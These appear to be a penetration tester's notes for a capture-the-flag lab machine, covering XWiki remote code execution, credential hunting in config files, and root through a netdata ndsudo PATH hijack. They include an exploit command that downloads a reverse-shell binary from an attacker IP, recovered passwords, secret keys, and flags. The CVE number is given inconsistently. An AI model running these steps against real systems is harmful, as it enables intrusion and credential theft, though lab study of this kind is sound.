# Enumeration

| Property              | Value               |
| --------------------- | ------------------- |
| IP                    | 10.10.11.80         |
| OS family             |                     |
| Ports                 | 22,80,8080          |
| Domain                |                     |
| Hostname              |                     |
| Web server            | nginx 1.18.0 (80),  |
| Web server language   |                     |
| Web server frameworks |                     |

## Foothold
Initial enumeration
- Interesting ports: 80, 8080

HTTP (80)
- wiki.editor.htb runs  XWiki Debian 15.10.8 -> RCE available for 15.10.10, so maybe also this version
- Searched for Xwiki 15.10.8 exploit online and found CVE-2024-24893 -> exploit GitHub repo: git clone https://github.com/gunzf0x/CVE-2025-24893.git
- Some URLs (like http://wiki.editor.htb/xwiki/bin/downloadrev) return HTTP 500 for some Jetty error
- Login at http://wiki.editor.htb/xwiki/bin/login/XWiki/XWikiLogin

HTTP (8080)
- robots.txt says most bin actions are disallowed

Shell as `xwiki`
- Default dir: `/usr/lib/xwiki-jetty`
- `/var/lib/xwiki` also contains useful info
- `grep -R -i password -l` finds many files, including webapps/xwiki/WEB-INF/hibernate.cfg.xml, which contains database creds `xwiki:theEd1t0rTeam99` -> password also works for the `oliver` user

xwiki config properties (/var/lib/xwiki/data/configuration.properties)
```bash
xwiki.authentication.validationKey = \uBF48\u0EE2\u03FE\u4B0F\u3C8E\u35DA\uEEB8\u4013\u1E90\uF9A7\u4040\u28EA\uD217\u288BF\u6AF7\u377E\u295C\uC98D\u17FB5\uD3D4\u967F\uB8DE\u955B\uD54B\uEE55\u890D\uAFFC\u993B\u1C49\u9B87
xwiki.authentication.encryptionKey = \uC327\u7B18\u1FFE\u913D\uEDBD\u6C85\uE778\uD7C6\u91D0\uA56F\uE1CB\u014B\uD03E\u9E5D\uED9D\uB44A\u3A0C\u1C76\uF0D6\u8289\u645F\u6EB8\u00EB\u99DA\u589E\uE3CE\uC24A\u9486\u5EAB\u2E85\uCCEB\uAF4D
```

Commands
```bash
gobuster vhost -u http://editor.htb -w $SUBDOMS100k  --append-domain editor.htb
searchsploit xwiki  # Some exploits

feroxbuster --url http://wiki.editor.htb --wordlist $DIRBBIG -x html,java  # Finds http://wiki.editor.htb/xwiki/bin/* for many commands

# Exploit XWiki CVE
python3 CVE-2024-24893.py -t http://$ip:8080 -c 'ping -c1 10.10.14.11'
python3 CVE-2024-24893.py -t http://wiki.editor.htb -c 'wget http://10.10.14.11/revy.elf -O /tmp/revy.elf'  # Follow up with other commands to get shell -> required reverse shell for port 80 though

# On target
find / -perm -u=s -type f 2>/dev/null  # Finds files in /opt/netdata
grep -R -i password -l  # Finds many files
grep -R -i username -l

wget http://$ip:10123  # With HTTP server listening there to get all xwiki files, though it's way too much
```
## Privilege escalation

| Property       | Value               |
| -------------- | ------------------ |
| Internal ports 3306, 8125, 19999, ,  |
| Processes                            |
| Architecture                         |
| Kernel versi                         |
| OS name                              |
| Mounts                               |
| Hostname                             |
Logged in as `oliver`
- Remember /opt/netdata binaries found with `find / -perm -u=s -type f 2>/dev/null`
- `id` shows we're in the `netdata` group
- One of the binaries sound interesting. It's called `ndsudo`
- Just Googling `ndsudo` finds a CVE from 2024: CVE-2024-32019 (https://github.com/netdata/netdata/security/advisories/GHSA-pmhq-4cxq-wj93)
- Exploiting CVE-2024-32019
	- `./ndsudo nvme-list`  -> `nvme` not found in PATH
	- `PATH=/usr/local/sbin:/usr/local/bin:/usr/sbin:/usr/bin:/sbin:/bin:/usr/games:/usr/local/games:/snap/bin:/home/oliver/.local/bin`
	- `cp /tmp/revy /home/oliver/.local/bin/nvme`
	- `chmod +x /home/oliver/.local/bin/nvme`
	- `./ndsudo nvme-list` runs the shell, but only as `oliver`
		- We have to set `uid` and `gid` to 0 ourselves to explicitly abuse the SETUID bit
		- PoC here: https://github.com/AliElKhatteb/CVE-2024-32019-POC
		- Build with Ubuntu 22.04 LTS Docker container with `gcc` on it -> move the compiled exploit to the target to get root with `./ndsudo nvme-list` this time

Commands
```bash
```
# Data
Users

| Username | Password          | Hash | Email | Comments |
| -------- | ----------------- | ---- | ----- | -------- |
| oliver   | `theEd1t0rTeam99` |      |       |          |
| neal     |                   |      |       |          |
|          |                   |      |       |          |

Database tables for database `placeholder`

| Table | Columns |
| ----- | ------- |
|       |         |

# Exploitation commands
```bash
```

# Flags

| user.txt | 77cecde21a2226b30a46549486a41ccb |
| -------- | -------------------------------- |
| root.txt | 2951f3ab9f5ccd9f411f13f0d7f14782 |
# Lessons learned
Gathering creds for privilege escalation as `www-data` or similar
- Having too many files found with `grep -R -i password` can be a problem, especially if the files are huge
	- Take your time, don't want to miss anything
	- Make a short list of the most interesting files and check those first
		- `grep -R -i password -l | grep cfg`
		- `grep -R -i password -l | grep conf`
		- `grep -R -i password -l | grep -E 'conf|cfg'`
	- Have shell full screen when you're searching through files -> more to see is good
	- Filter out uninteresting file extensions first
	- Download the files with `wget -r` for local checking if necessary
	- Search for known usernames too
	- Check which files overlap with `grep -R -i sql -l`

Docker for `gcc` compilation of exploits to run on a target
- Dockerfile with the target Ubuntu version or OS corresponding to the target from `cat /etc/issue`
```Dockerfile
FROM ubuntu:22.04

ENV DEBIAN_FRONTEND=noninteractive

RUN apt-get update && \
    apt-get install -y --no-install-recommends \
        build-essential \
        gcc \
        g++ \
        make \
        manpages-dev && \
    rm -rf /var/lib/apt/lists/*

# Should link this working directory to local
WORKDIR /src

CMD ["gcc", "--version"]

```

Interact with it to compile your exploit there
```bash
docker build -t gcc-container .
docker run -it --rm -v "$PWD":/src gcc-container bash
gcc exploit.c -o exploit
```
